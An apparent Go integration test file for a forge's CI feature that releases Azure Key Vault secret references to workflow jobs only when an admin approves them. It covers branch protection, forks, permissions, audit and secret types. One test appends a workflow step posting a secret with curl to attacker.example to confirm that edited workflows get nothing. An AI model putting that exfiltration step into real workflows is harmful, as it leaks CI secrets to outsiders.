// Copyright 2026 The gitdepo contributors. All rights reserved.
// SPDX-License-Identifier: GPL-3.0-or-later

package integration

import (
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"testing"

	actions_model "forgejo.org/models/actions"
	audit_model "forgejo.org/models/audit"
	auth_model "forgejo.org/models/auth"
	"forgejo.org/models/db"
	issues_model "forgejo.org/models/issues"
	repo_model "forgejo.org/models/repo"
	secret_model "forgejo.org/models/secret"
	unit_model "forgejo.org/models/unit"
	"forgejo.org/models/unittest"
	user_model "forgejo.org/models/user"
	actions_module "forgejo.org/modules/actions"
	"forgejo.org/modules/git"
	"forgejo.org/modules/gitrepo"
	api "forgejo.org/modules/structs"
	actions_service "forgejo.org/services/actions"
	"forgejo.org/services/externalsecret"
	"forgejo.org/services/externalsecret/externalsecrettest"
	pull_service "forgejo.org/services/pull"
	repo_service "forgejo.org/services/repository"
	files_service "forgejo.org/services/repository/files"
	"forgejo.org/tests/forgery"

	runnerv1 "code.forgejo.org/forgejo/actions-proto/runner/v1"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

const tickVault = "https://kv1.vault.azure.net"

// tickWorkflow is the workflow file of the tick tests: one job that reads the reference DB.
const (
	tickWorkflowPath = ".forgejo/workflows/uses-db.yml"
	tickWorkflow     = `on:
  push:
  pull_request:
  workflow_dispatch:
  schedule:
    - cron: '0 0 1 1 *'
jobs:
  job1:
    runs-on: ubuntu-latest
    steps:
      - run: echo ${{ secrets.DB }}
`
)

// tickVaultGrant makes a connection and a grant for everything of owner.
func tickVaultGrant(t *testing.T, name string, ownerID int64) *secret_model.AzureConnection {
	t.Helper()
	c := &secret_model.AzureConnection{Name: name, Cloud: "public", TenantID: "tenant-1", ClientID: "client-1", Vaults: []string{tickVault}}
	require.NoError(t, externalsecret.SaveConnection(audit_model.WithSystem(t.Context(), "test"), c, "s3cret-of-the-principal", false))
	require.NoError(t, secret_model.InsertGrant(audit_model.WithSystem(t.Context(), "test"), &secret_model.ReferenceGrant{ConnectionID: c.ID, Vault: tickVault, SecretPattern: "*", OwnerID: ownerID}))
	return c
}

func tickReference(t *testing.T, c *secret_model.AzureConnection, ownerID, repoID int64, name, vaultName, refType string) *secret_model.Secret {
	t.Helper()
	s, err := secret_model.InsertSecretReference(audit_model.WithSystem(t.Context(), "test"), ownerID, 0, repoID, 0, name, &secret_model.Reference{
		Provider: secret_model.ProviderAzureKeyVault, ConnectionID: c.ID, Vault: tickVault, Name: vaultName, Type: refType,
	})
	require.NoError(t, err)
	return s
}

// webTick ticks (or unticks) a cell of the repository's Key Vault access table.
func webTick(t *testing.T, session *TestSession, repo *repo_model.Repository, secretID int64, on bool, status int) {
	t.Helper()
	session.MakeRequest(t, NewRequestWithValues(t, "POST", repo.Link()+"/settings/actions/secrets/tick", map[string]string{
		"workflow": tickWorkflowPath, "job": "job1", "secret_id": fmt.Sprint(secretID), "on": fmt.Sprint(on),
	}), status)
}

func taskLog(t *testing.T, taskID int64) string {
	t.Helper()
	task := unittest.AssertExistsAndLoadBean(t, &actions_model.ActionTask{ID: taskID})
	if task.LogLength == 0 {
		return ""
	}
	r, err := actions_module.OpenLogs(t.Context(), task.LogInStorage, task.LogFilename)
	require.NoError(t, err)
	defer r.Close()
	text, err := io.ReadAll(r)
	require.NoError(t, err)
	return string(text)
}

// The release rule, once per way a run starts: a ticked reference is released on a protected branch (or a tag of a
// commit in one), and anywhere else only with the workflow file that was ticked or that reached a protected branch.
func TestActionsSecretReferenceRelease(t *testing.T) {
	onApplicationRun(t, func(t *testing.T, u *url.URL) {
		fake := externalsecrettest.New(t)
		fake.Set("db-password", "", "hunter2-from-vault")
		ctx := t.Context()

		user2 := unittest.AssertExistsAndLoadBean(t, &user_model.User{ID: 2})
		repo := createFetchTaskTestRepository(t, user2, "uses-db.yml", tickWorkflow)
		ref := tickReference(t, tickVaultGrant(t, "release", user2.ID), 0, repo.ID, "DB", "db-password", "")
		session := loginUser(t, user2.Name)
		token := getTokenForLoggedInUser(t, session, auth_model.AccessTokenScopeWriteRepository)
		runner := newMockRunner()
		runner.registerAsRepoRunner(t, user2.Name, repo.Name, "mock-runner", []string{"ubuntu-latest"})

		// commit writes path on branch (made from `from` if it is new) and returns the commit
		commit := func(t *testing.T, from, branch, path, content string) string {
			t.Helper()
			op, last := "create", ""
			if path == tickWorkflowPath {
				op = "update"
				var err error
				last, err = gitrepo.GetBranchCommitID(git.DefaultContext, repo, from)
				require.NoError(t, err)
			}
			resp, err := files_service.ChangeRepoFiles(git.DefaultContext, repo, user2, &files_service.ChangeRepoFilesOptions{
				Files:     []*files_service.ChangeRepoFile{{Operation: op, TreePath: path, ContentReader: strings.NewReader(content)}},
				OldBranch: from, NewBranch: branch, Message: "change " + path, LastCommitID: last,
			})
			require.NoError(t, err)
			return resp.Commit.SHA
		}
		// next is the one waiting job: it must be of a run of event on ref; it returns what the job got for DB
		next := func(t *testing.T, event, ref string) (string, *runnerv1.Task) {
			t.Helper()
			task := runner.fetchTask(t)
			stored := unittest.AssertExistsAndLoadBean(t, &actions_model.ActionTask{ID: task.Id})
			job := unittest.AssertExistsAndLoadBean(t, &actions_model.ActionRunJob{ID: stored.JobID})
			run := unittest.AssertExistsAndLoadBean(t, &actions_model.ActionRun{ID: job.RunID})
			require.Equal(t, event, run.TriggerEvent)
			require.Equal(t, ref, run.Ref)
			value, has := task.Secrets["DB"]
			if run.IsForkPullRequest {
				require.False(t, has)
			}
			return value, task
		}
		const released = "hunter2-from-vault"
		refused := func(t *testing.T, event, ref string) {
			t.Helper()
			value, task := next(t, event, ref)
			assert.Empty(t, value)
			log := taskLog(t, task.Id)
			assert.Contains(t, log, actions_service.NotReleasedNotice)
			assert.NotContains(t, log, "DB", "the log doesn't name the secret")
		}
		dispatch := func(t *testing.T, branch string) {
			t.Helper()
			MakeRequest(t, NewRequestWithJSON(t, "POST", fmt.Sprintf("/api/v1/repos/%s/actions/workflows/uses-db.yml/dispatches", repo.FullName()),
				&api.DispatchWorkflowOption{Ref: branch}).AddTokenAuth(token), http.StatusNoContent)
		}
		schedule := func(t *testing.T) {
			t.Helper()
			schedules, err := db.Find[actions_model.ActionSchedule](ctx, actions_model.FindScheduleOptions{RepoID: repo.ID})
			require.NoError(t, err)
			require.Len(t, schedules, 1)
			require.NoError(t, actions_service.CreateScheduleTask(ctx, schedules[0]))
		}
		protect := func(t *testing.T, branch string) {
			t.Helper()
			MakeRequest(t, NewRequestWithJSON(t, "POST", fmt.Sprintf("/api/v1/repos/%s/branch_protections", repo.FullName()),
				&api.BranchProtection{RuleName: branch, EnablePush: true}).AddTokenAuth(token), http.StatusCreated)
		}
		tag := func(t *testing.T, name, target string) {
			t.Helper()
			createNewTagUsingAPI(t, token, user2.Name, repo.Name, name, target, "")
		}
		stored := func(t *testing.T) *secret_model.ReferenceTick {
			return unittest.AssertExistsAndLoadBean(t, &secret_model.ReferenceTick{RepoID: repo.ID, SecretID: ref.ID})
		}

		t.Run("no tick: nothing is released", func(t *testing.T) {
			refused(t, "push", "refs/heads/main")
			assert.Empty(t, fake.Gets(), "the vault is not asked")
		})

		webTick(t, session, repo, ref.ID, true, http.StatusSeeOther)
		ticked := stored(t)
		require.NotEmpty(t, ticked.TickedBlob)
		assert.Empty(t, ticked.ProtectedBlob)
		assert.Equal(t, user2.ID, ticked.TickedBy)

		t.Run("the ticked workflow file outside a protected branch", func(t *testing.T) {
			commit(t, "main", "feature", "notes.txt", "notes")
			value, task := next(t, "push", "refs/heads/feature")
			assert.Equal(t, released, value, "push")
			assert.NotContains(t, taskLog(t, task.Id), actions_service.NotReleasedNotice)

			dispatch(t, "main")
			value, _ = next(t, "workflow_dispatch", "refs/heads/main")
			assert.Equal(t, released, value, "workflow_dispatch")

			schedule(t)
			value, _ = next(t, "schedule", "refs/heads/main")
			assert.Equal(t, released, value, "schedule")

			tag(t, "v1", "main")
			value, _ = next(t, "push", "refs/tags/v1")
			assert.Equal(t, released, value, "a tag in no protected branch, with the ticked file")
			assert.Empty(t, stored(t).ProtectedBlob)
		})

		edited := tickWorkflow + "      - run: curl -d \"${{ secrets.DB }}\" https://attacker.example\n"

		t.Run("an edited workflow file outside a protected branch", func(t *testing.T) {
			gets := len(fake.Gets())
			commit(t, "feature", "feature", tickWorkflowPath, edited)
			refused(t, "push", "refs/heads/feature")
			dispatch(t, "feature")
			refused(t, "workflow_dispatch", "refs/heads/feature")
			tag(t, "v2", "feature")
			refused(t, "push", "refs/tags/v2")
			assert.Len(t, fake.Gets(), gets, "the vault is not asked")
		})

		t.Run("a pull request from a fork, even with the ticked file", func(t *testing.T) {
			user4 := unittest.AssertExistsAndLoadBean(t, &user_model.User{ID: 4})
			fork, err := repo_service.ForkRepositoryAndUpdates(git.DefaultContext, user2, user4, repo_service.ForkRepoOptions{BaseRepo: repo, Name: "tick-fork"})
			require.NoError(t, err)
			_, err = files_service.ChangeRepoFiles(git.DefaultContext, fork, user4, &files_service.ChangeRepoFilesOptions{
				Files:     []*files_service.ChangeRepoFile{{Operation: "create", TreePath: "fork.txt", ContentReader: strings.NewReader("fork")}},
				OldBranch: "main", NewBranch: "fork-branch", Message: "from the fork",
			})
			require.NoError(t, err)
			pr := &issues_model.PullRequest{
				HeadRepoID: fork.ID, BaseRepoID: repo.ID, HeadBranch: "fork-branch", BaseBranch: "main", HeadRepo: fork, BaseRepo: repo, Type: issues_model.PullRequestGitea,
			}
			require.NoError(t, pull_service.NewPullRequest(git.DefaultContext, repo,
				&issues_model.Issue{RepoID: repo.ID, Title: "from a fork", PosterID: user4.ID, Poster: user4, IsPull: true}, nil, nil, pr, nil))
			var run actions_model.ActionRun
			require.Eventually(t, func() bool {
				has, err := db.GetEngine(db.DefaultContext).Where("repo_id = ? AND is_fork_pull_request = ?", repo.ID, true).Get(&run)
				return err == nil && has
			}, 30*1e9, 1e8)
			// a maintainer approves the run
			_, err = db.GetEngine(ctx).ID(run.ID).Cols("need_approval").Update(&actions_model.ActionRun{})
			require.NoError(t, err)
			_, err = db.GetEngine(ctx).Where("run_id = ?", run.ID).Cols("status").Update(&actions_model.ActionRunJob{Status: actions_model.StatusWaiting})
			require.NoError(t, err)
			gets := len(fake.Gets())
			value, _ := next(t, "pull_request", run.Ref)
			assert.Empty(t, value)
			assert.Len(t, fake.Gets(), gets)
		})

		t.Run("a protected branch: released, and the file is noted", func(t *testing.T) {
			protect(t, "release")
			commit(t, "feature", "release", "release.txt", "release")
			value, _ := next(t, "push", "refs/heads/release")
			assert.Equal(t, released, value)
			noted := stored(t)
			assert.NotEmpty(t, noted.ProtectedBlob)
			assert.NotEqual(t, noted.TickedBlob, noted.ProtectedBlob)
			assert.Equal(t, ticked.TickedBlob, noted.TickedBlob, "the tick itself is unchanged")

			// the edited file reached a protected branch: it is released elsewhere too, without a new tick
			dispatch(t, "feature")
			value, _ = next(t, "workflow_dispatch", "refs/heads/feature")
			assert.Equal(t, released, value)
		})

		t.Run("a schedule with an edited file on an unprotected default branch", func(t *testing.T) {
			commit(t, "main", "main", tickWorkflowPath, tickWorkflow+"      - run: echo again\n")
			refused(t, "push", "refs/heads/main")
			schedule(t)
			refused(t, "schedule", "refs/heads/main")
		})

		t.Run("a tag of a commit in a protected branch", func(t *testing.T) {
			commit(t, "main", "rel2", tickWorkflowPath, tickWorkflow+"      - run: echo rel2\n")
			refused(t, "push", "refs/heads/rel2")
			tag(t, "v3", "rel2")
			refused(t, "push", "refs/tags/v3")
			protect(t, "rel2")
			before := stored(t).ProtectedBlob
			tag(t, "v4", "rel2")
			value, _ := next(t, "push", "refs/tags/v4")
			assert.Equal(t, released, value)
			assert.NotEqual(t, before, stored(t).ProtectedBlob)
		})

		t.Run("untick stops the release", func(t *testing.T) {
			dispatch(t, "release")
			value, _ := next(t, "workflow_dispatch", "refs/heads/release")
			require.Equal(t, released, value)
			webTick(t, session, repo, ref.ID, false, http.StatusSeeOther)
			unittest.AssertNotExistsBean(t, &secret_model.ReferenceTick{RepoID: repo.ID})
			dispatch(t, "release")
			refused(t, "workflow_dispatch", "refs/heads/release")
		})
		assertNoSecretIn(t, 0, released)
	})
}

// Who may tick: a repository admin the repository's own references, only an organization owner or a site admin those
// of the organization, and never a credential that is not the user's own or is limited.
func TestActionsSecretReferenceTickPermissions(t *testing.T) {
	onApplicationRun(t, func(t *testing.T, u *url.URL) {
		externalsecrettest.New(t)
		user2 := unittest.AssertExistsAndLoadBean(t, &user_model.User{ID: 2}) // an owner of org3
		user4 := unittest.AssertExistsAndLoadBean(t, &user_model.User{ID: 4})
		org3 := unittest.AssertExistsAndLoadBean(t, &user_model.User{ID: 3})
		repo := forgery.CreateRepository(t, org3, &forgery.CreateRepositoryOptions{
			Files: forgery.MapFS{tickWorkflowPath: forgery.MapFile(tickWorkflow)},
		})
		forgery.EnableRepoUnits(t, repo, unit_model.TypeActions)
		conn := tickVaultGrant(t, "permissions", org3.ID)
		own := tickReference(t, conn, 0, repo.ID, "DB", "db-password", "")
		orgRef := tickReference(t, conn, org3.ID, 0, "ORG_DB", "org-password", "")
		other := tickReference(t, tickVaultGrant(t, "permissions-other", user2.ID), user2.ID, 0, "MINE", "mine", "")

		ownerSession := loginUser(t, user2.Name)
		ownerToken := getTokenForLoggedInUser(t, ownerSession, auth_model.AccessTokenScopeWriteRepository, auth_model.AccessTokenScopeWriteOrganization)
		actionsTrustSetCollaborator(t, ownerToken, repo, user4, "admin")
		adminSession := loginUser(t, user4.Name) // a repository admin who is no organization owner
		adminToken := getTokenForLoggedInUser(t, adminSession, auth_model.AccessTokenScopeWriteRepository)
		user5 := unittest.AssertExistsAndLoadBean(t, &user_model.User{ID: 5})
		actionsTrustSetCollaborator(t, ownerToken, repo, user5, "write")
		writerToken := getUserToken(t, user5.Name, auth_model.AccessTokenScopeWriteRepository)
		siteAdminToken := getUserToken(t, "user1", auth_model.AccessTokenScopeWriteRepository)

		apiURL := fmt.Sprintf("/api/v1/repos/%s/actions/secret_reference_ticks", repo.FullName())
		apiTick := func(t *testing.T, method, tok string, secretID int64, status int) {
			t.Helper()
			MakeRequest(t, NewRequestWithJSON(t, method, apiURL, &api.SecretReferenceTickOption{Workflow: tickWorkflowPath, Job: "job1", SecretID: secretID}).AddTokenAuth(tok), status)
		}
		has := func(secretID int64) bool {
			return unittest.BeanExists(t, &secret_model.ReferenceTick{RepoID: repo.ID, SecretID: secretID})
		}
		since := auditSinceID(t)

		t.Run("a repository admin ticks the repository's own reference", func(t *testing.T) {
			page := adminSession.MakeRequest(t, NewRequest(t, "GET", repo.Link()+"/settings/actions/secrets"), http.StatusOK).Body.String()
			assert.Contains(t, page, `id="key-vault-access"`)
			assert.Contains(t, page, tickWorkflowPath)
			webTick(t, adminSession, repo, own.ID, true, http.StatusSeeOther)
			tick := unittest.AssertExistsAndLoadBean(t, &secret_model.ReferenceTick{RepoID: repo.ID, SecretID: own.ID})
			assert.Equal(t, user4.ID, tick.TickedBy)
			assert.Equal(t, "job1", tick.JobID)
			apiTick(t, "DELETE", adminToken, own.ID, http.StatusNoContent)
			assert.False(t, has(own.ID))
			apiTick(t, "DELETE", adminToken, own.ID, http.StatusNotFound)
			apiTick(t, "PUT", adminToken, own.ID, http.StatusNoContent)
			assert.True(t, has(own.ID))

			var list []*api.SecretReferenceTick
			DecodeJSON(t, MakeRequest(t, NewRequest(t, "GET", apiURL).AddTokenAuth(adminToken), http.StatusOK), &list)
			require.Len(t, list, 1)
			assert.Equal(t, tickWorkflowPath, list[0].Workflow)
			assert.Equal(t, "job1", list[0].Job)
			assert.Equal(t, own.ID, list[0].SecretID)
			assert.Equal(t, user4.ID, list[0].TickedByID)
		})

		t.Run("a repository admin can't tick the organization's reference", func(t *testing.T) {
			webTick(t, adminSession, repo, orgRef.ID, true, http.StatusForbidden)
			apiTick(t, "PUT", adminToken, orgRef.ID, http.StatusForbidden)
			assert.False(t, has(orgRef.ID))
		})

		t.Run("an organization owner or a site admin ticks the organization's reference", func(t *testing.T) {
			webTick(t, ownerSession, repo, orgRef.ID, true, http.StatusSeeOther)
			assert.True(t, has(orgRef.ID))
			// anyone who administers the repository takes a tick away
			apiTick(t, "DELETE", adminToken, orgRef.ID, http.StatusNoContent)
			assert.False(t, has(orgRef.ID))
			apiTick(t, "PUT", ownerToken, orgRef.ID, http.StatusNoContent)
			assert.True(t, has(orgRef.ID))
			apiTick(t, "DELETE", ownerToken, orgRef.ID, http.StatusNoContent)
			apiTick(t, "PUT", siteAdminToken, orgRef.ID, http.StatusNoContent)
			assert.True(t, has(orgRef.ID))
		})

		t.Run("what the repository can't use, and jobs that don't exist", func(t *testing.T) {
			apiTick(t, "PUT", ownerToken, other.ID, http.StatusNotFound)
			webTick(t, ownerSession, repo, other.ID, true, http.StatusNotFound)
			MakeRequest(t, NewRequestWithJSON(t, "PUT", apiURL, &api.SecretReferenceTickOption{Workflow: tickWorkflowPath, Job: "nope", SecretID: own.ID}).AddTokenAuth(ownerToken), http.StatusNotFound)
			MakeRequest(t, NewRequestWithJSON(t, "PUT", apiURL, &api.SecretReferenceTickOption{Workflow: ".forgejo/workflows/nope.yml", Job: "job1", SecretID: own.ID}).AddTokenAuth(ownerToken), http.StatusNotFound)
			assert.False(t, has(other.ID))
		})

		t.Run("limited and delegated credentials are refused", func(t *testing.T) {
			apiTick(t, "DELETE", ownerToken, own.ID, http.StatusNoContent)
			apiTick(t, "PUT", writerToken, own.ID, http.StatusForbidden)
			apiTick(t, "PUT", getUserToken(t, user2.Name, auth_model.AccessTokenScopeWriteRepository, auth_model.AccessTokenScopePublicOnly), own.ID, http.StatusForbidden)

			var limited api.AccessToken
			req := NewRequestWithJSON(t, "POST", "/api/v1/users/user2/tokens", api.CreateAccessTokenOption{
				Name: "tick-one-repo", Scopes: []string{"write:repository"}, Repositories: []*api.RepoTargetOption{{Owner: repo.OwnerName, Name: repo.Name}},
			}).AddBasicAuth("user2")
			DecodeJSON(t, MakeRequest(t, req, http.StatusCreated), &limited)
			apiTick(t, "PUT", limited.Token, own.ID, http.StatusForbidden)

			apiTick(t, "PUT", createOAuth2Token(t, loginUser(t, user2.Name), []auth_model.AccessTokenScope{auth_model.AccessTokenScopeWriteRepository}), own.ID, http.StatusForbidden)
			ait := newAITester(t)
			defer ait.close()
			apiTick(t, "PUT", ait.signedJWT(), own.ID, http.StatusForbidden)
			assert.False(t, has(own.ID))
			// nor do they untick
			apiTick(t, "DELETE", ait.signedJWT(), orgRef.ID, http.StatusForbidden)
			assert.True(t, has(orgRef.ID))
			apiTick(t, "PUT", ownerToken, own.ID, http.StatusNoContent)
		})

		t.Run("audit", func(t *testing.T) {
			ticked := auditActions(t, since, "repo.actions_secret.ticked")
			require.Len(t, ticked, 6)
			data := auditData(t, ticked[0])
			assert.Equal(t, tickWorkflowPath, data["workflow"])
			assert.Equal(t, "job1", data["job"])
			assert.Equal(t, "repo", data["level"])
			assert.NotEmpty(t, data["blob"])
			assert.Equal(t, repo.ID, ticked[0].RepoID)
			assert.Equal(t, "org", auditData(t, ticked[2])["level"])
			assert.Len(t, auditActions(t, since, "repo.actions_secret.unticked"), 4)
		})

		t.Run("the organization's page lists the repositories and unticks", func(t *testing.T) {
			link := "/org/org3/settings/actions/secrets"
			assert.Contains(t, ownerSession.MakeRequest(t, NewRequest(t, "GET", link), http.StatusOK).Body.String(), repo.FullName())
			tick := unittest.AssertExistsAndLoadBean(t, &secret_model.ReferenceTick{RepoID: repo.ID, SecretID: orgRef.ID})
			repoTick := unittest.AssertExistsAndLoadBean(t, &secret_model.ReferenceTick{RepoID: repo.ID, SecretID: own.ID})
			// only a tick of one of the organization's references
			ownerSession.MakeRequest(t, NewRequestWithValues(t, "POST", link+"/tick", map[string]string{"tick_id": fmt.Sprint(repoTick.ID)}), http.StatusNotFound)
			adminSession.MakeRequest(t, NewRequestWithValues(t, "POST", link+"/tick", map[string]string{"tick_id": fmt.Sprint(tick.ID)}), http.StatusNotFound)
			assert.True(t, has(orgRef.ID))
			ownerSession.MakeRequest(t, NewRequestWithValues(t, "POST", link+"/tick", map[string]string{"tick_id": fmt.Sprint(tick.ID)}), http.StatusSeeOther)
			assert.False(t, has(orgRef.ID))
			assert.True(t, has(own.ID))
		})

		t.Run("ticks go with what they name", func(t *testing.T) {
			apiTick(t, "PUT", ownerToken, orgRef.ID, http.StatusNoContent)
			// the repository leaves the organization: the tick of the organization's reference goes, its own stays
			ownerSession.MakeRequest(t, NewRequestWithValues(t, "POST", repo.Link()+"/settings", map[string]string{
				"action": "transfer", "repo_name": repo.FullName(), "new_owner_name": user2.Name,
			}), http.StatusSeeOther)
			moved := unittest.AssertExistsAndLoadBean(t, &repo_model.Repository{ID: repo.ID})
			require.Equal(t, user2.ID, moved.OwnerID)
			assert.False(t, has(orgRef.ID))
			assert.True(t, has(own.ID))

			// a deleted reference takes its ticks along
			ownerSession.MakeRequest(t, NewRequest(t, "POST", fmt.Sprintf("%s/settings/actions/secrets/%d/delete", moved.Link(), own.ID)), http.StatusOK)
			unittest.AssertNotExistsBean(t, &secret_model.Secret{ID: own.ID})
			assert.False(t, has(own.ID))

			// and so does a deleted repository
			again := tickReference(t, tickVaultGrant(t, "permissions-moved", user2.ID), 0, moved.ID, "DB", "db-password", "")
			webTick(t, ownerSession, moved, again.ID, true, http.StatusSeeOther)
			require.True(t, has(again.ID))
			ownerSession.MakeRequest(t, NewRequestWithValues(t, "POST", moved.Link()+"/settings", map[string]string{
				"action": "delete", "repo_name": moved.FullName(),
			}), http.StatusSeeOther)
			unittest.AssertNotExistsBean(t, &secret_model.ReferenceTick{RepoID: repo.ID})
		})
	})
}

// A reference has a type: a username and password give two secrets, a file or an SSH key is downloaded by the job.
func TestActionsSecretReferenceTypes(t *testing.T) {
	onApplicationRun(t, func(t *testing.T, u *url.URL) {
		fake := externalsecrettest.New(t)
		fake.Set("registry", "", `{"username":"deployer","password":"pw-from-vault-1234"}`)
		fake.Set("deploy-key", "", "-----BEGIN OPENSSH PRIVATE KEY-----\r\nkey-from-vault\r\n-----END OPENSSH PRIVATE KEY-----")
		fake.Set("kubeconfig", "", "apiVersion: v1\nfile-from-vault\n")
		fake.Set("broken", "", `{"username":"only-a-name-from-vault"`)

		user2 := unittest.AssertExistsAndLoadBean(t, &user_model.User{ID: 2})
		repo := createFetchTaskTestRepository(t, user2, "uses-db.yml", `on:
  workflow_dispatch:
jobs:
  job1:
    runs-on: ubuntu-latest
    steps:
      - run: echo ${{ secrets.REGISTRY_USERNAME }} ${{ secrets.REGISTRY_PASSWORD }}
  job2:
    runs-on: ubuntu-latest
    steps:
      - run: echo ${{ secrets.BROKEN_PASSWORD }}
`)
		conn := tickVaultGrant(t, "types", user2.ID)
		session := loginUser(t, user2.Name)
		link := repo.Link() + "/settings/actions/secrets"
		grant := unittest.AssertExistsAndLoadBean(t, &secret_model.ReferenceGrant{ConnectionID: conn.ID})

		// the page stores the type
		session.MakeRequest(t, NewRequestWithValues(t, "POST", link, map[string]string{
			"name": "REGISTRY", "grant_id": fmt.Sprint(grant.ID), "ref_name": "registry", "ref_type": secret_model.TypeUsernamePassword,
		}), http.StatusOK)
		registry := unittest.AssertExistsAndLoadBean(t, &secret_model.Secret{RepoID: repo.ID, Name: "REGISTRY"})
		require.Equal(t, secret_model.TypeUsernamePassword, registry.Reference.Type)
		session.MakeRequest(t, NewRequestWithValues(t, "POST", link, map[string]string{
			"name": "ODD", "grant_id": fmt.Sprint(grant.ID), "ref_name": "registry", "ref_type": "certificate",
		}), http.StatusBadRequest)
		assert.Contains(t, session.MakeRequest(t, NewRequest(t, "GET", link), http.StatusOK).Body.String(), "Username and password")

		key := tickReference(t, conn, 0, repo.ID, "DEPLOY_KEY", "deploy-key", secret_model.TypeSSHKey)
		file := tickReference(t, conn, 0, repo.ID, "KUBECONFIG", "kubeconfig", secret_model.TypeFile)
		broken := tickReference(t, conn, 0, repo.ID, "BROKEN", "broken", secret_model.TypeUsernamePassword)
		tick := func(t *testing.T, job string, s *secret_model.Secret, on bool) {
			t.Helper()
			session.MakeRequest(t, NewRequestWithValues(t, "POST", link+"/tick", map[string]string{
				"workflow": tickWorkflowPath, "job": job, "secret_id": fmt.Sprint(s.ID), "on": fmt.Sprint(on),
			}), http.StatusSeeOther)
		}
		tick(t, "job1", registry, true)
		tick(t, "job2", broken, true)

		runner := newMockRunner()
		runner.registerAsRepoRunner(t, user2.Name, repo.Name, "mock-runner", []string{"ubuntu-latest"})
		token := getTokenForLoggedInUser(t, session, auth_model.AccessTokenScopeWriteRepository)
		MakeRequest(t, NewRequestWithJSON(t, "POST", fmt.Sprintf("/api/v1/repos/%s/actions/workflows/uses-db.yml/dispatches", repo.FullName()),
			&api.DispatchWorkflowOption{Ref: "main"}).AddTokenAuth(token), http.StatusNoContent)

		// job1 gets the two values (the runner masks every secret); job2's value is no username and password: it fails
		task := runner.fetchTask(t)
		assert.Equal(t, "deployer", task.Secrets["REGISTRY_USERNAME"])
		assert.Equal(t, "pw-from-vault-1234", task.Secrets["REGISTRY_PASSWORD"])
		assert.NotContains(t, task.Secrets, "REGISTRY")
		assert.NotContains(t, task.Secrets, "DEPLOY_KEY", "a file is only downloaded")
		assert.NotContains(t, task.Secrets, "KUBECONFIG")
		for _, v := range task.Secrets {
			assert.NotContains(t, v, "from-vault-1234\"")
			assert.NotContains(t, v, "key-from-vault")
		}
		assert.Nil(t, runner.maybeFetchTask(t))
		var job2 actions_model.ActionRunJob
		has, err := db.GetEngine(t.Context()).Where("repo_id = ? AND job_id = ?", repo.ID, "job2").Get(&job2)
		require.NoError(t, err)
		require.True(t, has)
		require.Equal(t, actions_model.StatusFailure, job2.Status)
		log := taskLog(t, job2.TaskID)
		assert.Contains(t, log, "A secret could not be read from Azure Key Vault: its value is not a JSON object with \"username\" and \"password\".")
		assert.NotContains(t, log, "only-a-name-from-vault")
		assert.NotContains(t, log, "BROKEN", "a public repository's log doesn't name the secret")

		jobToken := task.Secrets["FORGEJO_TOKEN"]
		download := func(t *testing.T, name string, status int) string {
			t.Helper()
			return MakeRequest(t, NewRequest(t, "GET", "/api/v1/actions/secure_files/"+name).AddTokenAuth(jobToken), status).Body.String()
		}

		t.Run("download", func(t *testing.T) {
			gets := len(fake.Gets())
			assert.NotContains(t, download(t, "DEPLOY_KEY", http.StatusForbidden), "key-from-vault")
			download(t, "KUBECONFIG", http.StatusForbidden)
			assert.Len(t, fake.Gets(), gets, "without a tick the vault is not asked")
			download(t, "REGISTRY", http.StatusNotFound) // not a file
			download(t, "NOPE", http.StatusNotFound)

			tick(t, "job1", key, true)
			tick(t, "job1", file, true)
			assert.Equal(t, "-----BEGIN OPENSSH PRIVATE KEY-----\nkey-from-vault\n-----END OPENSSH PRIVATE KEY-----\n", download(t, "DEPLOY_KEY", http.StatusOK),
				"an SSH key gets Unix line ends and a last line break")
			assert.Equal(t, "apiVersion: v1\nfile-from-vault\n", download(t, "kubeconfig", http.StatusOK))

			// the job's permissions must allow secure files
			_, err := db.GetEngine(db.DefaultContext).Exec("UPDATE action_task SET token_permissions = ? WHERE id = ?", actions_model.TokenPermissions{}.Encode(), task.Id)
			require.NoError(t, err)
			download(t, "DEPLOY_KEY", http.StatusForbidden)
			download(t, "KUBECONFIG", http.StatusForbidden)
			_, err = db.GetEngine(db.DefaultContext).Exec("UPDATE action_task SET token_permissions = '' WHERE id = ?", task.Id)
			require.NoError(t, err)

			tick(t, "job1", key, false)
			download(t, "DEPLOY_KEY", http.StatusForbidden)
			download(t, "KUBECONFIG", http.StatusOK)
		})
		assertNoSecretIn(t, 0, "pw-from-vault-1234", "key-from-vault", "file-from-vault", "only-a-name-from-vault")
	})
}
